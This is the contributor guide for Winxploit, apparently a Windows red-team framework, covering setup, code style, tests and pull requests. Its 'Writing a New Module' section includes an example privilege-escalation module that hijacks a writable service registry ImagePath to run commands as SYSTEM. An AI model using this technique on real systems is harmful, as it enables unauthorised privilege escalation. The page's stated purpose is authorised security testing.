---
layout: default
title: Contributing
---

# Contributing

[Back to Home](./)

Contributions to Winxploit are welcome. This guide covers setting up the development environment, coding standards, testing, writing new modules, and submitting pull requests.

---

## Development Setup

### 1. Fork and Clone

```bash
# Fork the repository on GitHub, then:
git clone https://github.com/YOUR_USERNAME/Winxploit.git
cd Winxploit
```

### 2. Create a Virtual Environment

```bash
python3 -m venv .venv
source .venv/bin/activate
```

### 3. Install Development Dependencies

```bash
pip install -e ".[dev]"
```

This installs Winxploit in editable mode along with all development tools:
- **ruff** -- Linter and formatter
- **mypy** -- Static type checker
- **pytest** -- Test runner
- **pytest-cov** -- Coverage reporting
- **pytest-asyncio** -- Async test support
- **pre-commit** -- Git hook management

### 4. Install Pre-commit Hooks

```bash
pre-commit install
```

This configures automatic linting and formatting checks on every commit.

### 5. Verify Setup

```bash
# Run tests
pytest

# Run linter
ruff check .

# Run type checker
mypy winxploit/

# Run formatter check
ruff format --check .
```

---

## Project Structure

```
Winxploit/
├── winxploit/              # Main package
│   ├── __init__.py
│   ├── cli.py              # CLI entry point and argument parsing
│   ├── console.py          # Interactive console (REPL)
│   ├── core/               # Core framework
│   │   ├── module.py       # BaseModule class
│   │   ├── session.py      # Session management
│   │   ├── transport.py    # Transport base and implementations
│   │   ├── opsec.py        # OPSEC engine
│   │   ├── database.py     # Database models and ORM
│   │   ├── workspace.py    # Workspace management
│   │   └── config.py       # Configuration management
│   ├── api/                # REST API
│   │   ├── server.py       # FastAPI application
│   │   ├── routes/         # API route handlers
│   │   └── websocket.py    # WebSocket handler
│   ├── modules/            # Built-in modules
│   │   ├── recon/
│   │   ├── escalation/
│   │   ├── credential/
│   │   ├── ad/
│   │   ├── lateral/
│   │   ├── evasion/
│   │   ├── persistence/
│   │   ├── relay/
│   │   ├── payload/
│   │   └── auxiliary/
│   ├── web/                # React Web UI (v1.1.0+)
│   └── utils/              # Shared utilities
├── tests/                  # Test suite
│   ├── conftest.py
│   ├── test_core/
│   ├── test_modules/
│   ├── test_api/
│   └── test_transports/
├── docs/                   # Documentation
│   └── site/               # GitHub Pages site
├── docker-compose.yml
├── Dockerfile
├── pyproject.toml
├── README.md
└── LICENSE
```

---

## Code Style

Winxploit follows strict code quality standards enforced by automated tooling.

### Ruff (Linter and Formatter)

Ruff handles both linting and formatting. Configuration is in `pyproject.toml`:

```toml
[tool.ruff]
target-version = "py311"
line-length = 100

[tool.ruff.lint]
select = [
    "E",    # pycodestyle errors
    "W",    # pycodestyle warnings
    "F",    # pyflakes
    "I",    # isort (import sorting)
    "N",    # pep8-naming
    "UP",   # pyupgrade
    "B",    # flake8-bugbear
    "SIM",  # flake8-simplify
    "TCH",  # flake8-type-checking
    "RUF",  # ruff-specific rules
]

[tool.ruff.format]
quote-style = "double"
indent-style = "space"
```

### Running Ruff

```bash
# Check for lint errors
ruff check .

# Auto-fix lint errors
ruff check --fix .

# Check formatting
ruff format --check .

# Auto-format
ruff format .
```

### Mypy (Type Checking)

All code should include type annotations. Mypy configuration in `pyproject.toml`:

```toml
[tool.mypy]
python_version = "3.11"
strict = true
warn_return_any = true
warn_unused_configs = true
disallow_untyped_defs = true
```

### Running Mypy

```bash
mypy winxploit/
```

### General Style Guidelines

- Use type annotations for all function signatures and class attributes
- Use `pathlib.Path` instead of string paths
- Use `logging` instead of print statements
- Use f-strings for string formatting
- Maximum line length: 100 characters
- Use descriptive variable names (avoid single-letter names except in comprehensions)
- Docstrings: Google style

---

## Running Tests

### Full Test Suite

```bash
pytest
```

### With Coverage

```bash
pytest --cov=winxploit --cov-report=html
# Open htmlcov/index.html in a browser
```

### Specific Tests

```bash
# Run tests for a specific module category
pytest tests/test_modules/test_escalation/

# Run a specific test file
pytest tests/test_core/test_session.py

# Run a specific test function
pytest tests/test_core/test_session.py::test_session_creation

# Run tests matching a keyword
pytest -k "potato"
```

### Test Configuration

Tests are configured in `pyproject.toml`:

```toml
[tool.pytest.ini_options]
testpaths = ["tests"]
asyncio_mode = "auto"
markers = [
    "slow: marks tests as slow (deselect with '-m \"not slow\"')",
    "integration: marks integration tests requiring external services",
]
```

### Running Fast Tests Only

```bash
# Skip slow and integration tests
pytest -m "not slow and not integration"
```

---

## Writing a New Module

All modules inherit from `BaseModule` and follow a consistent interface. Here is a step-by-step guide to creating a new module.

### 1. Create the Module File

Create a new Python file in the appropriate category directory:

```bash
# Example: new escalation module
touch winxploit/modules/escalation/registry/new_technique.py
```

### 2. Implement the Module

```python
"""New registry-based privilege escalation technique."""

from __future__ import annotations

from typing import ClassVar

from winxploit.core.module import BaseModule, ModuleInfo, ModuleOption, OpsecLevel
from winxploit.core.session import Session


class Module(BaseModule):
    """Exploit a specific registry misconfiguration for privilege escalation."""

    info: ClassVar[ModuleInfo] = ModuleInfo(
        name="New Technique",
        path="escalation/registry/new_technique",
        category="escalation",
        description=(
            "Exploits a specific registry misconfiguration where [describe the "
            "vulnerability]. This allows a low-privileged user to escalate to "
            "SYSTEM by [describe the mechanism]."
        ),
        author="Your Name",
        references=[
            "https://example.com/research-blog-post",
            "https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-XXXX-XXXXX",
        ],
        opsec_level=OpsecLevel.MEDIUM,
        reliability="Good",
        targets=["Windows 10", "Windows 11", "Windows Server 2019", "Windows Server 2022"],
    )

    options: ClassVar[list[ModuleOption]] = [
        ModuleOption(
            name="SESSION",
            required=True,
            description="Session to run module on",
        ),
        ModuleOption(
            name="REGISTRY_KEY",
            required=False,
            default=r"HKLM\SOFTWARE\VulnApp\Config",
            description="Target registry key to exploit",
        ),
        ModuleOption(
            name="PAYLOAD_CMD",
            required=False,
            default="cmd.exe /c whoami > C:\\Windows\\Temp\\wx_out.txt",
            description="Command to execute as SYSTEM",
        ),
    ]

    async def check(self, session: Session) -> bool:
        """Check if the target is vulnerable without exploiting.

        Returns:
            True if the target appears vulnerable, False otherwise.
        """
        self.print_status("Checking for vulnerable registry key...")

        # Check if the registry key exists and is writable
        result = await session.execute_ps(
            f'Test-Path "{self.get_option("REGISTRY_KEY")}"'
        )

        if "True" in result.output:
            # Check permissions
            perm_check = await session.execute_ps(
                f'(Get-Acl "{self.get_option("REGISTRY_KEY")}").Access '
                f'| Where-Object {{ $_.IdentityReference -match $env:USERNAME }}'
            )

            if "FullControl" in perm_check.output or "WriteKey" in perm_check.output:
                self.print_good("Target appears VULNERABLE")
                self.print_info(f"Registry key is writable: {self.get_option('REGISTRY_KEY')}")
                return True

        self.print_error("Target does not appear vulnerable")
        return False

    async def run(self, session: Session) -> None:
        """Execute the privilege escalation exploit.

        Args:
            session: The active session to run the module on.
        """
        self.print_status("Exploiting registry misconfiguration...")

        # Step 1: Backup original value
        original = await session.execute_ps(
            f'Get-ItemProperty -Path "{self.get_option("REGISTRY_KEY")}" -Name ImagePath'
        )
        self.track_artifact("registry", self.get_option("REGISTRY_KEY"), original.output)

        # Step 2: Modify the registry key
        payload = self.get_option("PAYLOAD_CMD")
        await session.execute_ps(
            f'Set-ItemProperty -Path "{self.get_option("REGISTRY_KEY")}" '
            f'-Name ImagePath -Value "{payload}"'
        )
        self.print_status("Registry key modified with payload")

        # Step 3: Trigger the vulnerable service
        await session.execute_ps("Restart-Service VulnService")
        self.print_status("Service restarted, waiting for execution...")

        # Step 4: Wait and verify
        await self.sleep(3)
        result = await session.execute_ps("type C:\\Windows\\Temp\\wx_out.txt")

        if "nt authority\\system" in result.output.lower():
            self.print_good("Privilege escalation successful!")
            self.print_good(f"Command executed as: {result.output.strip()}")

            # Open elevated session
            elevated_session = await self.open_session(session, elevated=True)
            self.print_good(f"Session {elevated_session.id} opened as SYSTEM")
        else:
            self.print_error("Exploitation failed")

        # Step 5: Cleanup (restore original value)
        await session.execute_ps(
            f'Set-ItemProperty -Path "{self.get_option("REGISTRY_KEY")}" '
            f'-Name ImagePath -Value "{original.output.strip()}"'
        )
        self.print_status("Registry key restored to original value")
        self.mark_artifact_cleaned("registry", self.get_option("REGISTRY_KEY"))
```

### 3. Key Module Methods

| Method | Required | Description |
|---|---|---|
| `run(session)` | Yes | Main execution logic |
| `check(session)` | No | Pre-flight vulnerability check |
| `cleanup(session)` | No | Remove artifacts from target |

### 4. Helper Methods (from BaseModule)

| Method | Description |
|---|---|
| `self.print_status(msg)` | Print informational message `[*]` |
| `self.print_good(msg)` | Print success message `[+]` |
| `self.print_error(msg)` | Print error message `[-]` |
| `self.print_warning(msg)` | Print warning message `[!]` |
| `self.get_option(name)` | Get the value of a module option |
| `self.track_artifact(type, path, data)` | Register an artifact with the OPSEC engine |
| `self.mark_artifact_cleaned(type, path)` | Mark an artifact as cleaned up |
| `self.open_session(session, elevated)` | Open a new session (e.g., elevated) |
| `self.sleep(seconds)` | Async sleep |
| `self.save_loot(type, description, data)` | Save loot to the workspace |
| `self.add_credential(type, username, secret)` | Add credential to the store |

### 5. Write Tests

Create a test file at `tests/test_modules/test_escalation/test_new_technique.py`:

```python
"""Tests for the new_technique escalation module."""

import pytest

from winxploit.modules.escalation.registry.new_technique import Module


@pytest.fixture
def module():
    return Module()


def test_module_info(module):
    assert module.info.name == "New Technique"
    assert module.info.category == "escalation"
    assert module.info.opsec_level.name == "MEDIUM"


def test_module_options(module):
    session_opt = next(o for o in module.options if o.name == "SESSION")
    assert session_opt.required is True


@pytest.mark.asyncio
async def test_check_vulnerable(module, mock_session):
    """Test check method against a vulnerable target."""
    mock_session.execute_ps.side_effect = [
        MockResult("True"),  # Test-Path
        MockResult("FullControl"),  # Get-Acl
    ]
    result = await module.check(mock_session)
    assert result is True


@pytest.mark.asyncio
async def test_check_not_vulnerable(module, mock_session):
    """Test check method against a non-vulnerable target."""
    mock_session.execute_ps.return_value = MockResult("False")
    result = await module.check(mock_session)
    assert result is False
```

### 6. Register the Module

Modules are auto-discovered by the framework. Simply placing the file in the correct directory with a `Module` class that inherits from `BaseModule` is sufficient. Run `reload` in the console to pick up new modules.

---

## Web UI Development

*New in v1.1.0*

Winxploit includes a React-based Web UI in the `src/winxploit/web/` directory. The frontend is built with React, TypeScript, and Vite, and communicates with the Winxploit REST API backend.

### Prerequisites

- Node.js 18+ and npm 9+
- The Winxploit REST API running (for development)

### Setup

```bash
# Navigate to the Web UI directory
cd src/winxploit/web

# Install dependencies
npm install

# Start the development server (hot reload)
npm run dev
```

The development server starts at `http://localhost:5173` and proxies API requests to the Winxploit backend.

### Building for Production

```bash
# Build the production bundle
cd src/winxploit/web
npm run build
```

The build output is placed in `src/winxploit/web/dist/` and is served by the Winxploit backend when the Web UI is enabled.

### Project Structure

```
src/winxploit/web/
├── src/
│   ├── components/     # React components (sessions, modules, creds, etc.)
│   ├── hooks/          # Custom React hooks (WebSocket, API client)
│   ├── pages/          # Page-level components
│   ├── services/       # API client and WebSocket service
│   ├── styles/         # CSS/SCSS styles (BRC4-inspired dark theme)
│   ├── App.tsx         # Main application component
│   └── main.tsx        # Entry point
├── public/             # Static assets
├── index.html          # HTML template
├── vite.config.ts      # Vite configuration
├── tsconfig.json       # TypeScript configuration
└── package.json        # Node.js dependencies
```

### Code Style (Frontend)

- TypeScript strict mode enabled
- ESLint + Prettier for linting and formatting
- Run `npm run lint` before submitting PRs that modify frontend code
- Run `npm run format` to auto-format

### Testing (Frontend)

```bash
# Run frontend tests
npm run test

# Run with coverage
npm run test -- --coverage
```

---

## Pull Request Guidelines

### Before Submitting

1. **Run the full test suite** and ensure all tests pass:
   ```bash
   pytest
   ```

2. **Run linting and formatting**:
   ```bash
   ruff check .
   ruff format .
   mypy winxploit/
   ```

3. **Write tests** for any new functionality. Aim for at least 80% coverage on new code.

4. **Update documentation** if your change affects user-facing behavior.

### PR Checklist

- [ ] All tests pass (`pytest`)
- [ ] Code passes linting (`ruff check .`)
- [ ] Code is formatted (`ruff format .`)
- [ ] Type annotations pass (`mypy winxploit/`)
- [ ] New functionality includes tests
- [ ] Documentation updated (if applicable)
- [ ] Commit messages are clear and descriptive
- [ ] No secrets, credentials, or API keys committed

### Branch Naming

Use descriptive branch names:

```
feature/new-potato-variant
fix/winrm-timeout-handling
docs/update-module-reference
refactor/session-management
```

### Commit Messages

Follow conventional commit style:

```
feat: add EF Potato escalation module

Implements the EF Potato privilege escalation technique that abuses
EfsRpcOpenFileRaw for NTLM reflection and token impersonation.

Closes #42
```

Prefixes: `feat`, `fix`, `docs`, `refactor`, `test`, `chore`, `ci`

### Submitting the PR

1. Push your branch to your fork.
2. Open a pull request against the `main` branch of `Cy-S3c/Winxploit`.
3. Fill in the PR template with:
   - Summary of changes
   - Type of change (feature, fix, docs, etc.)
   - Testing performed
   - Related issues
4. Wait for CI checks to pass.
5. Respond to review feedback.

---

## Reporting Issues

When reporting bugs, please include:

- Winxploit version (`winxploit --version`)
- Python version (`python3 --version`)
- Operating system and version
- Steps to reproduce
- Expected behavior
- Actual behavior
- Relevant log output (with `--verbose`)

Use the GitHub Issues template at [github.com/Cy-S3c/Winxploit/issues](https://github.com/Cy-S3c/Winxploit/issues).

---

## Code of Conduct

This project is intended for authorized security testing and educational purposes only. All contributors must:

- Only test against systems they own or have explicit written authorization to test
- Follow responsible disclosure practices
- Not include actual malware, backdoors, or destructive payloads in contributions
- Treat all community members with respect

---

## License

Winxploit is licensed under the MIT License. By contributing, you agree that your contributions will be licensed under the same terms.

---

[Back to Home](./) | [Previous: Docker](docker)
